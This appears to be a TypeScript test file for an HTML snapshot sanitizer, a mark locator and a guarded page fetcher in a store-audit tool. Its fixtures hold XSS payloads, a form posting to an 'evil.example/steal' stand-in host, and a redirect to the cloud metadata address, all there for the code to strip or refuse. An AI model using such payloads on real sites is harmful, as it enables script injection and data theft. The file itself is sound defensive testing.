/**
 * Snapshot tests (workspace preview): store HTML is untrusted, so the
 * sanitizer must leave nothing executable; the locator must find the
 * exact elements the checkers' evidence points at.
 */

import { describe, it, expect, beforeAll, afterAll } from "vitest";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import * as cheerio from "cheerio";
import { buildDemoStore } from "../demo-store/build.mjs";
import { sanitizeSnapshot, locateMarks, fetchSnapshotHtml, SNAPSHOT_MAX_BYTES } from "../lib/snapshot";

const ORIGIN = "https://demo.example";
let dir = "";
const page = (rel: string) => fs.readFileSync(path.join(dir, rel), "utf8");

beforeAll(() => {
  dir = fs.mkdtempSync(path.join(os.tmpdir(), "snap-"));
  buildDemoStore(dir, ORIGIN);
});
afterAll(() => fs.rmSync(dir, { recursive: true, force: true }));

describe("sanitizeSnapshot", () => {
  const hostile = `<!DOCTYPE html><html><head>
<meta http-equiv="refresh" content="0;url=https://evil.example">
<script>alert(1)</script><script src="/x.js"></script>
<base href="https://evil.example/">
</head><body onload="alert(2)">
<noscript><img src="/tracker.gif"></noscript>
<iframe src="https://evil.example"></iframe><object data="x"></object><embed src="y">
<a href="javascript:alert(3)" onclick="alert(4)">click</a>
<img src="/a.png" onerror="alert(5)" data-src="/b.png">
<img data-src="/lazy.png">
<form action="https://evil.example/steal" method="post"><input name="q"></form>
<svg><script>alert(6)</script><a xlink:href="javascript:alert(7)">s</a></svg>
<div style="background:url(javascript:alert(8))">x</div>
</body></html>`;

  it("removes everything that can run or navigate", () => {
    const out = sanitizeSnapshot(hostile, `${ORIGIN}/products/x`);
    expect(out).not.toMatch(/<script/i);
    expect(out).not.toMatch(/\son[a-z]+\s*=/i);
    expect(out).not.toMatch(/javascript:/i);
    expect(out).not.toMatch(/<iframe|<object|<embed|<noscript/i);
    expect(out).not.toMatch(/http-equiv="refresh"/i);
    expect(out).not.toContain("evil.example");
  });

  it("adds our base href and a no-script CSP first in head", () => {
    const $ = cheerio.load(sanitizeSnapshot(hostile, `${ORIGIN}/products/x`));
    expect($("base").length).toBe(1);
    expect($("base").attr("href")).toBe(`${ORIGIN}/products/x`);
    const csp = $('meta[http-equiv="Content-Security-Policy"]').attr("content") ?? "";
    expect(csp).toContain("script-src 'none'");
    // The CSP must permit our own <base> (else assets resolve against
    // the app's origin and every image breaks) — and only that origin.
    expect(csp).toContain(`base-uri ${ORIGIN}`);
    expect(csp).not.toContain("base-uri 'none'");
    expect($("head").children().first().is('meta[http-equiv="Content-Security-Policy"]')).toBe(true);
  });

  it("neutralises forms and promotes lazy data-src images", () => {
    const $ = cheerio.load(sanitizeSnapshot(hostile, `${ORIGIN}/`));
    expect($("form").attr("action")).toBeUndefined();
    expect($('img[src="/lazy.png"]').length).toBe(1);
  });

  it("refuses pages over the size cap", () => {
    expect(() => sanitizeSnapshot("x".repeat(SNAPSHOT_MAX_BYTES + 1), ORIGIN)).toThrow(/too large/i);
  });
});

describe("locateMarks — demo store evidence", () => {
  it("finds the planted broken link on the wool beanie page", () => {
    const url = `${ORIGIN}/products/wool-beanie`;
    const r = locateMarks(sanitizeSnapshot(page("products/wool-beanie.html"), url), url, [
      { n: 1, selector: `a[href="${ORIGIN}/products/merino-scarf"]` },
    ]);
    expect(r.located).toEqual([1]);
    const $ = cheerio.load(r.html);
    expect($('[data-sd="1"]').text()).toBe("Merino Scarf");
  });

  it("finds the 2 MB hero and the alt-less image; meta is page-level", () => {
    const url = `${ORIGIN}/products/canvas-tote`;
    const r = locateMarks(sanitizeSnapshot(page("products/canvas-tote.html"), url), url, [
      { n: 2, selector: 'img[src="canvas-tote-hero.png"]' },
      { n: 5, selector: 'img[src="canvas-tote-hero.png"]' },
      { n: 3 }, // Missing meta description — no element to point at
    ]);
    expect(r.located.sort()).toEqual([2, 5]);
    expect(r.pageLevel).toEqual([3]);
    const $ = cheerio.load(r.html);
    expect($('img[data-sd="2,5"]').length).toBe(1);
  });

  it("marks every h1 for the multiple-h1 finding", () => {
    const html = `<html><head></head><body><h1>A</h1><h1>B</h1></body></html>`;
    const r = locateMarks(html, ORIGIN, [{ n: 4, selector: "h1" }]);
    expect(cheerio.load(r.html)('[data-sd="4"]').length).toBe(2);
  });

  it("treats unknown, unmatched or hostile selectors as page-level, never throws", () => {
    const url = `${ORIGIN}/products/wool-beanie`;
    const html = page("products/wool-beanie.html");
    const r = locateMarks(html, url, [
      { n: 6, selector: 'a[href="https://demo.example/nope"]' },
      { n: 7, selector: '"]; * { } a[href="' },
      { n: 8, selector: "button.tap-target:nth-child(3)" },
      { n: 9, selector: "*" },
    ]);
    expect(r.located).toEqual([]);
    expect(r.pageLevel.sort()).toEqual([6, 7, 8, 9]);
  });
});

describe("fetchSnapshotHtml — guarded fetch", () => {
  const html = (body: string, status = 200, headers: Record<string, string> = {}) =>
    new Response(body, { status, headers: { "content-type": "text/html; charset=utf-8", ...headers } });

  it("follows a public redirect and reports the final URL", async () => {
    const calls: string[] = [];
    const fake: typeof fetch = async (u, init) => {
      calls.push(String(u));
      expect(init?.redirect).toBe("manual");
      if (String(u) === "http://shop.example/") return new Response(null, { status: 301, headers: { location: "https://shop.example/" } });
      return html("<html><body>ok</body></html>");
    };
    const r = await fetchSnapshotHtml("http://shop.example/", fake);
    expect(r).toEqual({ ok: true, html: "<html><body>ok</body></html>", finalUrl: "https://shop.example/" });
    expect(calls).toHaveLength(2);
  });

  it("refuses a redirect to a private address without requesting it", async () => {
    const calls: string[] = [];
    const fake: typeof fetch = async (u) => {
      calls.push(String(u));
      return new Response(null, { status: 302, headers: { location: "http://169.254.169.254/latest/meta-data" } });
    };
    const r = await fetchSnapshotHtml("https://shop.example/", fake);
    expect(r.ok).toBe(false);
    expect(calls).toEqual(["https://shop.example/"]);
  });

  it("gives up after 3 redirects, rejects non-HTML and oversize pages", async () => {
    const loop: typeof fetch = async (u) =>
      new Response(null, { status: 302, headers: { location: `${String(u)}x` } });
    expect((await fetchSnapshotHtml("https://shop.example/", loop)).ok).toBe(false);
    const pdf: typeof fetch = async () => new Response("%PDF", { headers: { "content-type": "application/pdf" } });
    expect((await fetchSnapshotHtml("https://shop.example/", pdf)).ok).toBe(false);
    const big: typeof fetch = async () => html("x".repeat(SNAPSHOT_MAX_BYTES + 1));
    expect((await fetchSnapshotHtml("https://shop.example/", big)).ok).toBe(false);
    const gone: typeof fetch = async () => html("nope", 404);
    expect(await fetchSnapshotHtml("https://shop.example/", gone)).toEqual({ ok: false, error: "The store returned HTTP 404." });
  });
});

describe("sanitizeSnapshot — store can't forge our pins (review N11)", () => {
  it("strips data-sd attributes and sd-* ids/classes the store supplies", () => {
    const out = sanitizeSnapshot(
      `<html><head></head><body><p data-sd="1,2" data-sd-x="y" id="sd-layer" class="sd-pin keep">x</p></body></html>`,
      ORIGIN,
    );
    const $ = cheerio.load(out);
    const p = $("p");
    expect(p.attr("data-sd")).toBeUndefined();
    expect(p.attr("data-sd-x")).toBeUndefined();
    expect(p.attr("id")).toBeUndefined();
    expect(p.attr("class")).toBe("keep");
  });

  it("then only locateMarks can add data-sd", () => {
    const html = sanitizeSnapshot(`<html><head></head><body><h1 data-sd="9">A</h1></body></html>`, ORIGIN);
    const r = locateMarks(html, ORIGIN, [{ n: 2, selector: "h1" }]);
    expect(cheerio.load(r.html)("h1").attr("data-sd")).toBe("2");
  });
});
